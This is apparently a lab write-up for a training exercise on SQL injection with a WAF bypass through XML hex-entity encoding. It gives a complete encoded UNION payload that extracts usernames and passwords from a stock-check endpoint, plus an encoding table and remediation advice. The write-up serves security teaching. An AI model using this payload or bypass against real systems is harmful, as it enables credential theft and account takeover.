# Lab: SQL Injection with Filter Bypass via XML Encoding

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection with filter bypass via XML encoding](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding)

## Overview

The stock check endpoint accepts an XML body. A WAF inspects the raw XML and blocks requests containing SQL keywords. By encoding the entire SQL payload as XML hex entities, the WAF sees harmless character references — but the XML parser decodes them before the SQL engine executes the query, allowing the injection to bypass the filter.

## Key Concepts

- **XML entity encoding for WAF bypass:** XML parsers decode character references (`&#xHH;`) before the application processes the value. A WAF scanning the raw request sees no SQL keywords; the database receives the fully decoded SQL.
- **Full payload encoding required:** Encoding only some keywords (e.g. `UNION SELECT`) is insufficient — WAFs also detect plaintext `username`, `password`, `FROM`, `users`. Every character of the SQL payload must be encoded.
- **Single-column response:** The stock check returns one value. Credentials are exfiltrated by concatenating username and password with a separator (`||'~'||`).

## Attack Flow

### Step 1 — Capture the stock check request

Intercept `POST /product/stock` in Burp Proxy. The XML body:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

### Step 2 — Confirm WAF blocks normal injection

```xml
<storeId>1 UNION SELECT NULL--</storeId>
```
Returns 403 — WAF detected.

### Step 3 — Encode the full payload as XML hex entities

The SQL to inject: `1 UNION SELECT username||'~'||password FROM users`

Every character after `1 ` encoded as `&#xHH;`:

```xml
<storeId>1 &#x55;&#x4e;&#x49;&#x4f;&#x4e;&#x20;&#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;&#x20;&#x75;&#x73;&#x65;&#x72;&#x6e;&#x61;&#x6d;&#x65;&#x7c;&#x7c;&#x27;&#x7e;&#x27;&#x7c;&#x7c;&#x70;&#x61;&#x73;&#x73;&#x77;&#x6f;&#x72;&#x64;&#x20;&#x46;&#x52;&#x4f;&#x4d;&#x20;&#x75;&#x73;&#x65;&#x72;&#x73;</storeId>
```

### Step 4 — Read the response

Returns `administrator~<password>`. Use the password to log in and delete carlos.

## Encoding Reference

| Character | Hex Entity |
|-----------|------------|
| Space | `&#x20;` |
| U | `&#x55;` |
| N | `&#x4e;` |
| I | `&#x49;` |
| O | `&#x4f;` |
| S | `&#x53;` |
| E | `&#x45;` |
| L | `&#x4c;` |
| C | `&#x43;` |
| T | `&#x54;` |
| \| | `&#x7c;` |
| ' | `&#x27;` |
| ~ | `&#x7e;` |
| F | `&#x46;` |
| R | `&#x52;` |
| M | `&#x4d;` |

## Remediation

- Use parameterised queries — WAF bypass is irrelevant if SQL is never constructed from user input.
- Validate and whitelist the `storeId` value (must be a positive integer).
